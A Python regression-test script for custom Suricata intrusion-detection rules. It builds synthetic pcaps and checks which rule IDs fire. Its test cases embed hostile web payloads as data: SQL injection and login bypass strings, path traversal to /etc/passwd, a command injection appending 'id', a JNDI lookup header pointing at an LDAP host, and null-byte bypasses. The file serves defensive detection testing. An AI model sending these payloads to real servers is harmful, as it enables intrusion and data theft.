#!/usr/bin/env python3
"""Rule regression tests: one synthetic pcap per case, replayed through the shipped Suricata sensor image.

Every success rule gets a positive case and the false-positive patterns found against real AOFs get negative cases
(an SPA answering 200 to a %00 path; a %00 probe followed by a normal 200 on the same keep-alive connection; an
injected login that fails; a single-row query). Packets are built with the standard library (documentation addresses
192.0.2.0/24 and 203.0.113.0/24), so the repository carries no binary captures.

usage: python3 tools/rule_tests.py [--image adf-sensor:local] [--keep DIR]
Exit status 0 = every expectation met. Needs Docker and an image built from docker/Dockerfile.sensor.
"""
from __future__ import annotations

import argparse
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
CLIENT, SERVER = "203.0.113.10", "192.0.2.10"


# ---- minimal pcap writer --------------------------------------------------------------------------------------------
def _csum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\0"
    s = sum(struct.unpack(f"!{len(data) // 2}H", data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def _ip(a: str) -> bytes:
    return bytes(int(x) for x in a.split("."))


def _packet(src, dst, sport, dport, seq, ack, flags, payload=b"") -> bytes:
    tcp_len = 20
    tcp = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, (tcp_len // 4) << 4, flags, 65535, 0, 0)
    pseudo = _ip(src) + _ip(dst) + struct.pack("!BBH", 0, 6, tcp_len + len(payload))
    tcp = tcp[:16] + struct.pack("!H", _csum(pseudo + tcp + payload)) + tcp[18:]
    total = 20 + tcp_len + len(payload)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, 1, 0x4000, 64, 6, 0, _ip(src), _ip(dst))
    ip = ip[:10] + struct.pack("!H", _csum(ip)) + ip[12:]
    eth = b"\x02\x00\x00\x00\x00\x02" + b"\x02\x00\x00\x00\x00\x01" + b"\x08\x00"
    return eth + ip + tcp + payload


SYN, ACK, PSH, FIN = 0x02, 0x10, 0x08, 0x01


def session(exchanges, sport=40000, dport=80) -> list:
    """One TCP connection carrying several request/response exchanges (keep-alive)."""
    c, s, out = 1000, 5000, []
    out.append(_packet(CLIENT, SERVER, sport, dport, c, 0, SYN))
    out.append(_packet(SERVER, CLIENT, dport, sport, s, c + 1, SYN | ACK))
    c, s = c + 1, s + 1
    out.append(_packet(CLIENT, SERVER, sport, dport, c, s, ACK))
    for req, resp in exchanges:
        for i in range(0, len(req), 1400):
            chunk = req[i:i + 1400]
            out.append(_packet(CLIENT, SERVER, sport, dport, c, s, PSH | ACK, chunk))
            c += len(chunk)
        out.append(_packet(SERVER, CLIENT, dport, sport, s, c, ACK))
        for i in range(0, len(resp), 1400):
            chunk = resp[i:i + 1400]
            out.append(_packet(SERVER, CLIENT, dport, sport, s, c, PSH | ACK, chunk))
            s += len(chunk)
        out.append(_packet(CLIENT, SERVER, sport, dport, c, s, ACK))
    out.append(_packet(CLIENT, SERVER, sport, dport, c, s, FIN | ACK))
    out.append(_packet(SERVER, CLIENT, dport, sport, s, c + 1, FIN | ACK))
    out.append(_packet(CLIENT, SERVER, sport, dport, c + 1, s + 1, ACK))
    return out


def write_pcap(path: Path, packets: list) -> None:
    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, p in enumerate(packets):
            f.write(struct.pack("<IIII", 1765000000 + i // 100, (i % 100) * 10000, len(p), len(p)))
            f.write(p)


def req(method, uri, headers=None, body=b"") -> bytes:
    h = {"Host": "app.example.org", "User-Agent": "rule-test/1.0", "Accept": "*/*", **(headers or {})}
    if body:
        h["Content-Length"] = str(len(body))
    return (f"{method} {uri} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n").encode() + body


def resp(status, body=b"", ctype="text/html; charset=utf-8", extra=None) -> bytes:
    reason = {200: "OK", 302: "Found", 401: "Unauthorized"}.get(status, "X")
    h = {"Content-Type": ctype, "Content-Length": str(len(body)), **(extra or {})}
    return (f"HTTP/1.1 {status} {reason}\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n").encode() + body


HTML = b"<!doctype html><html><head><title>App</title></head><body>ok</body></html>"
DVWA_ONE = b"<h1>Vulnerability: SQL Injection</h1><pre>ID: 1<br />First name: admin<br />Surname: admin</pre>"
DVWA_MANY = DVWA_ONE + b"<pre>ID: 1<br />First name: Gordon<br />Surname: Brown</pre><pre>First name: Hack<br />Surname: Me</pre>"

# name -> (exchanges, sids that MUST fire, sids that must NOT fire)
CASES = {
    "benign-page": ([(req("GET", "/", {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0"}), resp(200, HTML))],
                    [], ["*"]),
    "sqli-union": ([(req("GET", "/search?q=1%20UNION%20SELECT%201,2--"), resp(200, HTML))], [9261001], [9261056]),
    "sqli-error": ([(req("GET", "/item?id=1%27"), resp(500, b"You have an error in your SQL syntax near ''1''"))],
                   [9261050], []),
    "passwd-read": ([(req("GET", "/download?file=../../../../etc/passwd"),
                      resp(200, b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n", "text/plain"))],
                    [9261009, 9261010, 9261052], []),
    "rce-output": ([(req("GET", "/ping?ip=127.0.0.1%3Bid"), resp(200, b"uid=33(www-data) gid=33(www-data) groups=33(www-data)", "text/plain"))],
                   [9261012, 9261053], []),
    "jndi-header": ([(req("GET", "/", {"X-Api-Version": "${jndi:ldap://203.0.113.66/a}"}), resp(200, HTML))], [9261014], []),
    "nullbyte-spa-200-html": ([(req("GET", "/web-console/ServerInfo.jsp%00"), resp(200, HTML))], [9261011], [9261056]),
    "nullbyte-bypass": ([(req("GET", "/ftp/package.json.bak%2500.md"), resp(200, b'{"name":"app"}', "application/octet-stream"))],
                        [9261011, 9261056], []),
    "nullbyte-then-keepalive-200": ([(req("GET", "/index.php?x=%00"), resp(302, b"", extra={"Location": "login.php"})),
                                     (req("GET", "/php.ini"), resp(200, b"magic_quotes_gpc = Off\n", "text/plain"))],
                                    [9261011], [9261056]),
    "login-context": ([(req("POST", "/login", {"Content-Type": "application/x-www-form-urlencoded"},
                            b"username=alice&password=x"), resp(302, b"", extra={"Location": "/login?failed=1"}))],
                      [9261040], []),
    "testrange-juice-bypass": ([(req("POST", "/rest/user/login", {"Content-Type": "application/json"},
                                     b'{"email":"\' OR 1=1--","password":"x"}'),
                                 resp(200, b'{"authentication":{"token":"x"}}', "application/json"))], [9261051], []),
    "testrange-juice-failed-injection": ([(req("POST", "/rest/user/login", {"Content-Type": "application/json"},
                                               b'{"email":"\' AND 1=2--","password":"x"}'),
                                           resp(401, b"Invalid email or password.", "text/html"))], [], [9261051]),
    "testrange-dvwa-dump": ([(req("GET", "/vulnerabilities/sqli/?id=1%27+OR+%271%27%3D%271&Submit=Submit"), resp(200, DVWA_MANY))],
                            [9261054], []),
    "testrange-dvwa-one-row": ([(req("GET", "/vulnerabilities/sqli/?id=1&Submit=Submit"), resp(200, DVWA_ONE))], [], [9261054]),
}


def run(image: str, keep: str | None) -> int:
    work = Path(keep) if keep else Path(tempfile.mkdtemp(prefix="adf-rules-"))
    work.mkdir(parents=True, exist_ok=True)
    for i, (name, (ex, _, _)) in enumerate(CASES.items()):
        write_pcap(work / f"{name}.pcap", session(ex, sport=40000 + i))
    y = (ROOT / "deploy/suricata/adf-suricata.yaml").read_text(encoding="utf-8")
    y = y.replace("# - adf-testrange.rules", "- adf-testrange.rules").replace("default-rule-path: /opt/adf/rules", "default-rule-path: /w/rules")
    (work / "test.yaml").write_text(y, encoding="utf-8")
    shutil.copytree(ROOT / "rules", work / "rules", dirs_exist_ok=True)
    script = ('for f in /w/*.pcap; do n=$(basename "$f" .pcap); mkdir -p "/w/out/$n"; '
              'suricata --runmode single -k none -c /w/test.yaml -r "$f" -l "/w/out/$n" >/w/out/$n.log 2>&1 || echo "FAILED $n"; done')
    mount = f"{work.resolve()}:/w"
    r = subprocess.run(["docker", "run", "--rm", "--network", "none", "-v", mount, "--entrypoint", "sh", image, "-c", script],
                       capture_output=True, text=True, env={**os.environ, "MSYS_NO_PATHCONV": "1"})
    if r.returncode != 0 or "FAILED" in r.stdout:
        print(r.stdout, r.stderr, file=sys.stderr)
        return 2
    failures = 0
    print(f"{'case':38s} {'fired':40s} result")
    for name, (_, must, must_not) in CASES.items():
        eve = work / "out" / name / "eve.json"
        sids = sorted({json.loads(l)["alert"]["signature_id"] for l in eve.read_text().splitlines()
                       if '"event_type":"alert"' in l}) if eve.exists() else []
        bad = [s for s in must if s not in sids]
        bad += [s for s in sids if "*" in must_not or s in must_not]
        ok = not bad
        failures += not ok
        print(f"{name:38s} {str(sids):40s} {'ok' if ok else 'FAIL ' + str(bad)}")
    if not keep:
        shutil.rmtree(work, ignore_errors=True)
    print(f"{len(CASES) - failures}/{len(CASES)} cases as expected")
    return 1 if failures else 0


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--image", default="adf-sensor:local")
    ap.add_argument("--keep", help="keep pcaps and outputs in this directory")
    sys.exit(run(**vars(ap.parse_args())))
